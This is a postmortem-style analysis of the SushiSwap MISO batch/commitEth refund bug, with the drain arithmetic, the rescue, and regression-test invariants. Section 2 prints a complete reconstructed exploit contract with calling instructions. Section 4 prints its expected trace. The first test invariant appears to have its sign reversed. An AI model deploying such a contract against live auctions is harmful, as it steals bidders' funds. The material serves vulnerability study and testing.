SushiSwap MISO — the arithmetic, the exploit contract, and the rescue

The finder did not publish an exploit contract: his write-up describes opening Remix, writing a proof of
concept, breaking his fork during the London hard fork, and rebuilding a "poor man's mainnet fork on the
command line". The PoC itself is not in the post, so nothing here is presented as his code.

What follows is: the arithmetic done to the last wei (§1, from the contract's own formulas), a **reconstruction**
of the exploit contract (§2, written by us, marked as such, and minimal on purpose), the rescue as the war room
actually executed it (§3), and the numbers a run against a fork would print (§4).

================================================================================
§1  The arithmetic — why two calls are enough
================================================================================

State before the attacker acts, for an ETH Dutch auction that has been filled to (or near) its hard cap:

    B   = address(this).balance                     the contract's ETH — other bidders' money
    C   = marketStatus.commitmentsTotal             Σ commitments already recorded
    max = marketInfo.totalTokens * clearingPrice() / 1e18    the hard cap, in ETH
    R   = max - C                                   the capacity still open

`calculateCommitment(x)` clamps to the remaining capacity and returns the *allowed* amount:

    function calculateCommitment(uint256 _commitment) public view returns (uint256 committed) {
        uint256 maxCommitment = uint256(marketInfo.totalTokens).mul(clearingPrice()).div(1e18);
        if (uint256(marketStatus.commitmentsTotal).add(_commitment) > maxCommitment) {
            return maxCommitment.sub(uint256(marketStatus.commitmentsTotal));
        }
        return _commitment;
    }

`commitEth` turns that into a commitment plus a refund, and (in the vulnerable deployment) does nothing else:

    uint256 ethToTransfer = calculateCommitment(msg.value);          // clamped to R
    uint256 ethToRefund   = msg.value.sub(ethToTransfer);             // the change
    if (ethToTransfer > 0) { _addCommitment(_beneficiary, ethToTransfer); }
    if (ethToRefund > 0)   { _beneficiary.transfer(ethToRefund); }    // paid out of B

Now call it **twice** inside one `batch`, sending `msg.value = B` once:

  call 1   calculateCommitment(B) = R                (clamped)
           commitment += R;  commitmentsTotal = max
           refund = B - R                            -> attacker receives B - R

  call 2   calculateCommitment(B) = max - max = 0    (cap now full)
           commitment += 0
           refund = B - 0 = B                        -> attacker receives B

  attacker paid      B
  attacker received  (B - R) + B = 2B - R
  attacker net       B - R                          ETH, plus a commitment of R

  contract after     B + B - (B - R) - B = R        ETH, with commitmentsTotal = max

The attacker has taken **everything except the last tranche**, and holds a claim on that tranche — which, once
the (now full) auction is finalised, converts into `totalTokens · R / max` of the auction token. Free ETH and
free tokens in the same transaction, with no capital: send the contract its own balance, get it back twice.

The finder's example is the same math with smaller numbers (1 ETH of capacity left, 1 ETH sent, 100 calls):
commit 1 ETH on call 1, then 99 refunds of 1 ETH, and he walks away with 99 ETH and the tokens for the 1 ETH
commitment. Two calls is the minimum; N calls just lets you do it with a smaller `msg.value` — the product
(N − 1) · msg.value is what you take, and it is bounded by `B` and by block gas, not by anything in the
contract.

Two details that make it work, both of which are ordinary behaviour rather than a bug on their own:

  - inside `delegatecall`, `msg.value` is the **parent's** value. Every iteration sees the full B, not 0 and
    not `B / N`;
  - `commitmentsTotal` is read fresh on each iteration, so once the first call saturates the cap, every later
    call computes `ethToTransfer = 0` and refunds the whole `msg.value`.

`revertOnFail = true` in `batch` is the attacker's friend: all sub-calls must succeed, and they do — the
`.transfer(ethToRefund)` of 2300 gas is enough for an EOA beneficiary and, because `_beneficiary` is a
parameter, the attacker does not even need a contract that can receive ETH.

================================================================================
§2  The exploit contract — a reconstruction (ours, not the finder's)
================================================================================

Minimal by design: no state, no events, one call. Compatibility: the auction is `pragma solidity 0.6.12` and
uses `ABIEncoderV2`, so the calls array is `bytes[] memory`.

    // SPDX-License-Identifier: MIT
    pragma solidity 0.6.12;
    pragma experimental ABIEncoderV2;

    interface IBatchable {
        function batch(bytes[] calldata calls, bool revertOnFail)
            external payable
            returns (bool[] memory successes, bytes[] memory results);
    }

    /// @notice Drains a MISO DutchAuction that (a) inherits BoringBatchable and
    ///         (b) still refunds over-commitments. Send it the contract's balance.
    contract MisoDrain {
        function attack(address auction, address payable beneficiary, uint256 n) external payable {
            bytes memory one = abi.encodeWithSignature("commitEth(address,bool)", beneficiary, true);
            bytes[] memory calls = new bytes[](n);
            for (uint256 i = 0; i < n; i++) {
                calls[i] = one;
            }
            IBatchable(auction).batch{value: msg.value}(calls, true);
        }

        receive() external payable {}
    }

Call it as `attack(auction, attacker, 2)` with `msg.value = auction.balance` (or more, if you are willing to
fund the first refund). Reads and writes, in order:

  1. `batch` is `payable` — the ETH enters the *auction* contract, not this one;
  2. iteration 1 delegatecalls `commitEth(attacker, true)` in the auction's storage, with `msg.value` = B;
  3. `_addCommitment` writes `commitments[attacker] += R` and `commitmentsTotal = max`, emitting
     `AddedCommitment(attacker, R)`;
  4. the refund branch `.transfer(B - R)` to the attacker EOA;
  5. iteration 2 delegatecalls the same calldata: clamp returns 0, no commitment, `.transfer(B)` to the
     attacker EOA;
  6. `batch` returns true; the transaction ends with the auction holding R and owing `max`.

Then, separately and legitimately: once the auction is finalised, `withdrawTokens(attacker)` pays
`totalTokens · R / max` of the auction token — because `commitments[attacker]` is R and
`tokensClaimable` is proportional. The claim is indistinguishable from an honest bidder's.

If the auction has **not** saturated, the same primitive still works in the other direction: there is no
refund to harvest, but the commitments are inflated for one payment (free bidding), and the auction can
subsequently fail to finalise — `finalize()` pays `commitmentsTotal` and the balance is short — which is the
"botched auction" outcome the war room worried about for the concurrent batch auction.

================================================================================
§3  The rescue, as executed
================================================================================

Three options were on the table, per the war room accounts:

  1. do nothing and hope nobody notices — rejected;
  2. rescue the funds by exploiting the bug ourselves, hidden with Flashbots — kept as a fallback;
  3. buy the remaining allocation and finalise immediately, which requires admin permissions — chosen.

The rescue contract for (3): flash-loan ETH, commit up to the hard cap, call `finalize()` so the ETH leaves the
auction contract for the creator's wallet, repay the flash loan out of the same proceeds — no upfront capital.
That plan became unnecessary mid-build: the auction **sold out naturally** to a last-moment buyer, which is the
only condition (3) needed. The team on the call already held the admin keys, so `finalize()` was called
directly, and the commitments moved to a wallet the exploit could not touch. Sushi's postmortem states it
plainly: "since the auction had reached its max commitment we recommended the auction creator immediately
finalize the auction, thereby safeguarding funds from any potential harm. No user action is required. No funds
have been lost."

The concurrent **batch auction** had the same `batch` primitive and no refund path, so no ETH was at risk there.
The pause they designed for it, because it is the reusable part:

  - the auction calls an external point list on every ETH commitment
    (`require(IPointList(pointList).hasPoints(_addr, newCommitment))`);
  - point lists can be set while the auction is live, and the call is `view`, so the hook runs in a
    `STATICCALL` — it cannot write state (this is why "one commitment per tx.origin per block" was impossible);
  - but it can **read**: set the hook to `require(address(auction).balance >= commitmentsTotal)` and any
    transaction that inflates commitments beyond the ETH in the contract reverts. A test for it was written
    within the hour.

That is the same predicate the code fix adopted — which is why the fix is a solvency check and not a change to
`batch`.

================================================================================
§4  What a fork run prints
================================================================================

Against a fork of Ethereum mainnet at any block while a filled Dutch auction was live, the reconstruction
produces a transaction whose trace has exactly these steps — useful as the checklist for a regression test
against a redeployed contract:

    call  DutchAuction.batch{value: B}([commitEth(attacker,true), commitEth(attacker,true)], true)
      delegatecall commitEth(attacker, true)        msg.value = B
        calculateCommitment(B) -> R
        commitmentsTotal: C -> max                  (AddedCommitment(attacker, R))
        transfer(attacker, B - R)
      delegatecall commitEth(attacker, true)        msg.value = B
        calculateCommitment(B) -> 0
        transfer(attacker, B)
    end: auction balance = R, commitmentsTotal = max

The two invariants a patched contract must preserve, expressed as the deltas a test should assert:

    balance_before - balance_after  >=  commitmentsTotal_after - commitmentsTotal_before
      i.e. every wei of new commitment is backed by a wei that stayed in the contract;

    Σ refunds_out  <=  msg.value
      i.e. refunds across a whole transaction can never exceed what the transaction actually paid.

Both are violated by the trace above and both hold after the `require` in fix.md §2, because the batch's
second `transfer` would leave `commitmentsTotal > balance` and the check reverts the entire transaction —
including the first, successful call.
